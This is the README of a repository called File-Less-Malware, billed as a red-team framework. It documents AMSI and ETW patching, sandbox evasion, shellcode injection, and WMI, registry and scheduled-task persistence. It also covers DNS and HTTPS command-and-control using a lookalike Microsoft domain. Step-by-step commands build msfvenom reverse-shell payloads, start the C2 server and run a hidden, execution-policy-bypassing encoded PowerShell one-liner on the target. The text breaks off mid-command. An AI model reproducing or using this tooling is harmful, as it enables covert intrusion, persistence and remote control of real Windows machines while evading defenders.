
```markdown      
# File-Less-Malware      
      
Advanced fileless malware framework for authorized penetration testing and red team operations.        
Executes entirely in memory — no payload touches the disk.        
Built by **skynetfc**.      
      
```      
    ╔══════════════════════════════════════════════╗      
    ║              File-Less-Malware                       ║      
    ║       Advanced Fileless Malware Framework            ║      
    ║              skynetfc,                               ║      
    ╚══════════════════════════════════════════════╝      
```      
      
---      
      
## Table of Contents      
      
- [Overview](#overview)      
- [Features](#features)      
- [Architecture](#architecture)      
- [Project Structure](#project-structure)      
- [Quick Start](#quick-start)      
- [Detailed Usage](#detailed-usage)      
  - [1. Generate Payload](#1-generate-payload)      
  - [2. Configure Loader](#2-configure-loader)      
  - [3. Encode for One-Liner](#3-encode-for-one-liner)      
  - [4. Start C2 Server](#4-start-c2-server)      
  - [5. Deploy on Target](#5-deploy-on-target)      
- [Payload Stages](#payload-stages)      
- [Persistence Mechanisms](#persistence-mechanisms)      
- [C2 Communication](#c2-communication)      
- [Detection Evasion](#detection-evasion)      
- [Cleanup](#cleanup)      
- [Legal](#legal)      
- [License](#license)      
      
---      
      
## Overview      
      
**File-Less-Malware** is a complete, production-grade fileless malware framework designed for authorized penetration testers and red team operators. Unlike traditional malware that writes executables to disk, this framework operates entirely in system memory using native Windows tools (PowerShell, WMI, .NET APIs).      
      
The payload is XOR-encrypted at rest, decrypted only in memory, injected into a sacrificial process, and maintains persistence through WMI Event Subscriptions — all without ever touching the filesystem.      
      
---      
      
## Features      
      
| Feature | Description |      
|---------|-------------|      
| **100% Fileless** | No executables, scripts, DLLs, or artifacts written to disk |      
| **AMSI Bypass** | Multiple layered techniques disable PowerShell's Anti-Malware Scan Interface |      
| **ETW Patching** | Patches `EtwEventWrite` in ntdll.dll to prevent Event Tracing telemetry |      
| **Sandbox Evasion** | Detects VMs, analysis tools, sandboxes, low-resource environments, and exits cleanly |      
| **Process Injection** | Injects decrypted shellcode into a sacrificial process (notepad.exe, svchost.exe) via CreateRemoteThread |      
| **Self-Injection** | Alternative method — injects directly into the current PowerShell process |      
| **XOR Encryption** | Rolling 16-byte key encrypts shellcode in transit and at rest |      
| **WMI Persistence** | Fileless persistence via `__EventFilter` + `CommandLineEventConsumer` bindings — survives reboot |      
| **Registry Persistence** | Backup persistence via HKCU/HKLM Run keys |      
| **Scheduled Task** | Tertiary persistence as a hidden SYSTEM-level scheduled task |      
| **DNS Tunneling C2** | Encodes beacon data in DNS queries — blends with legitimate traffic, bypasses firewalls |      
| **HTTPS C2** | Secondary command channel that looks like a legitimate API call |      
| **Jitter-Based Beaconing** | Random sleep intervals (±30%) to defeat behavioral detection |      
| **No 3rd Party DLLs** | Pure PowerShell + native Windows API calls — no external dependencies |      
      
---      
      
## Architecture      
      
```      
┌──────────────────────────────────────────────────────────────────────────┐      
│                        File-Less-Malware Framework                       │      
│                           skynetfc                                       │      
├──────────────────────────────────────────────────────────────────────────┤      
│                                                                          │      
│  ┌──────────────┐    ┌──────────────┐    ┌──────────────┐               │      
│  │   Stage 0     │    │   Stage 1    │    │   Stage 2    │               │      
│  │  AMSI/ETW     │───▶│   Sandbox    │───▶│   Decrypt    │               │      
│  │   Bypass      │    │   Evasion    │    │   Shellcode  │               │      
│  └──────────────┘    └──────────────┘    └──────┬───────┘               │      
│                                                  │                       │      
│                                                  ▼                       │      
│                                          ┌──────────────┐               │      
│                                          │   Stage 3    │               │      
│                                          │   Process    │               │      
│                                          │   Injection  │               │      
│                                          └──────┬───────┘               │      
│                                                  │                       │      
│                    ┌─────────────────────────────┼──────────────────┐    │      
│                    ▼                             ▼                  ▼    │      
│            ┌──────────────┐             ┌──────────────┐   ┌──────────┐ │      
│            │   Stage 4    │             │   Stage 5    │   │  Stage 6 │ │      
│            │ Persistence  │             │  C2 Beacon   │   │  C2      │ │      
│            │ WMI+Reg+Task │             │  Loop        │   │  Server  │ │      
│            └──────────────┘             └──────────────┘   └──────────┘ │      
│                                                                          │      
└──────────────────────────────────────────────────────────────────────────┘      
      
Execution Flow:      
      
  1. Loader.ps1 executes (encoded command in memory)      
  2. Stage 0: AMSI + ETW are patched — no scanning, no telemetry      
  3. Stage 1: Sandbox/VM checks — if detected, runs benign decoy and exits      
  4. Stage 2: Base64-encoded encrypted shellcode is decoded and XOR-decrypted      
  5. Stage 3: Decrypted shellcode is injected into a sacrificial process      
  6. Stage 4: WMI Event Subscription + Registry + Task persistence is established      
  7. Stage 5: C2 beacon begins — DNS + HTTPS with jitter-based timing      
```      
      
---      
      
## Project Structure      
      
```      
File-Less-Malware/      
│      
├── README.md                              # This file      
├── LICENSE                                # MIT License      
│      
├── builder/                               # Payload generation tools      
│   ├── generate_payload.py                # Generates msfvenom shellcode, encrypts it      
│   └── requirements.txt                   # No Python dependencies needed      
│      
├── payload/                               # PowerShell payload stages      
│   ├── stage0_amsi_bypass.ps1             # AMSI & ETW bypass      
│   ├── stage1_sandbox_evasion.ps1         # Sandbox/VM detection      
│   ├── stage2_injection.ps1               # Process injection      
│   ├── stage3_persistence.ps1             # WMI + Registry + Task persistence      
│   ├── stage4_c2_beacon.ps1               # C2 beacon loop      
│   └── loader.ps1                         # Main orchestrator (all stages combined)      
│      
├── c2/                                    # Command & control server      
│   ├── server.py                          # HTTP + DNS C2 server      
│   └── requirements.txt                   # Python dependencies (dnslib)      
│      
└── docs/      
    └── operations.md                      # Full operations guide      
```      
      
---      
      
## Quick Start      
      
### Prerequisites      
      
| Tool | Purpose |      
|------|---------|      
| Kali Linux (or any Linux with msfvenom) | Generate shellcode |      
| Windows 10/11 test machine | Deploy and test the payload |      
| VPS with public IP | Host the C2 server |      
| Domain name (optional) | For DNS C2 channel |      
      
### Complete 5-Step Deploy      
      
```bash      
# STEP 1: Generate encrypted shellcode (on Kali)      
cd File-Less-Malware/builder      
python3 generate_payload.py --lhost YOUR_C2_IP --lport 443      
# Output: output/shellcode.b64 contains your base64 encrypted shellcode      
```      
      
```powershell      
# STEP 2: Edit payload/loader.ps1 on Windows      
# Open payload/loader.ps1 and set:      
#   $config.EncryptedShellcode = "<paste base64 from step 1>"      
#   $config.C2Domain = "your-c2-domain.com"      
#   $config.C2Port = 443      
```      
      
```powershell      
# STEP 3: Encode loader.ps1 for one-liner execution      
$content = Get-Content -Raw .\payload\loader.ps1      
$bytes = [System.Text.Encoding]::Unicode.GetBytes($content)      
$encoded = [Convert]::ToBase64String($bytes)      
Write-Host $encoded      
# Copy this entire base64 string      
```      
      
```bash      
# STEP 4: Start C2 server (on your VPS)      
cd File-Less-Malware/c2      
pip3 install -r requirements.txt      
sudo python3 server.py --domain your-c2-domain.com --http-port 443 --dns-port 53      
```      
      
```powershell      
# STEP 5: Deploy on target (run this on the target machine)      
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -EncodedCommand <BASE64_FROM_STEP_3>      
```      
      
---      
      
## Detailed Usage      
      
### 1. Generate Payload      
      
The payload generator creates msfvenom shellcode, encrypts it with a rolling XOR key, and outputs the base64-encoded encrypted shellcode.      
      
```bash      
cd builder      
      
# Basic usage      
python3 generate_payload.py --lhost 192.168.1.100 --lport 443      
      
# Specify payload type      
python3 generate_payload.py --lhost 192.168.1.100 --lport 4444 --payload reverse_tcp      
      
# Specify architecture      
python3 generate_payload.py --lhost 192.168.1.100 --lport 443 --arch x86      
      
# Use custom shellcode file (bypasses msfvenom)      
python3 generate_payload.py --lhost 192.168.1.100 --lport 443 --shellcode /path/to/custom.bin      
      
# Custom output directory      
python3 generate_payload.py --lhost 192.168.1.100 --lport 443 --output ./my_payload      
```      
      
**Output files:**      
      
| File | Description |      
|------|-------------|      
| `output/shellcode.raw` | Raw unencrypted shellcode (for reference) |      
| `output/shellcode.enc` | XOR-encrypted shellcode (binary) |      
| `output/shellcode.b64` | Base64-encoded encrypted shellcode **← use this in loader.ps1** |      
| `output/loader_stager.ps1` | Standalone stager script (decrypts only) |      
      
**Payload types:**      
      
| Type | Description |      
|------|-------------|      
| `reverse_tcp` | Standard TCP reverse shell |      
| `reverse_https` | HTTPS reverse shell (encrypted, stealthier) |      
| `reverse_http` | HTTP reverse shell |      
| `bind_tcp` | Bind shell (target listens, attacker connects) |      
      
---      
      
### 2. Configure Loader      
      
Open `payload/loader.ps1` and edit the configuration section:      
      
```powershell      
$config = @{      
    # C2 server domain and port      
    C2Domain        = "update.microsoft-helpline.com"  # CHANGE THIS      
    C2Port          = 443                               # CHANGE IF NEEDED      
    BeaconInterval  = 120                               # Seconds between beacons      
    JitterPercent   = 30                                # Random delay ±30%      
          
    # Target process for injection      
    TargetProcess   = "notepad.exe"                     # or svchost.exe, explorer.exe      
    InjectionMethod = "RemoteThread"                    # RemoteThread, APC, or Self      
          
    # Persistence settings      
    PersistEnabled  = $true      
    PersistInterval = 3600                              # 1 hour      
          
    # Encrypted shellcode (base64)      
    EncryptedShellcode = "PASTE_YOUR_BASE64_HERE"       # ← FROM generate_payload.py      
}      
```      
      
---      
      
### 3. Encode for One-Liner      
      
Encode the entire loader.ps1 into a single base64 PowerShell command for fileless execution:      
      
```powershell      
# Method 1: Direct encoding      
$content = Get-Content -Raw .\payload\loader.ps1      
$bytes = [System.Text.Encoding]::Unicode.GetBytes($content)      
$encoded = [Convert]::ToBase64String($bytes)      
Write-Host $encoded      
      
# Method 2: Compressed encoding (smaller payload)      
$content = Get-Content -Raw .\payload\loader.ps1      
$stream = New-Object System.IO.MemoryStream      
$compressor = New-Object System.IO.Compression.GZipStream($stream, [System.IO.Compression.CompressionMode]::Compress)      
$writer = New-Object System.IO.StreamWriter($compressor)      
$writer.Write($content)      
$writer.Close()      
$compressed = $stream.ToArray()      
$encoded = [Convert]::ToBase64String($compressed)      
Write-Host $encoded      
```      
      
**One-liner execution commands:**      
      
```powershell      
# Direct encoded execution (most reliable)      
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -EncodedCommand <BASE64>      
      
# Compressed + decoded execution (smaller payload)      
powershell -WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile -Command "$c=[Convert]::FromBase64String('<COMPRESSED_B64>');$s=New-Object IO.MemoryStream;
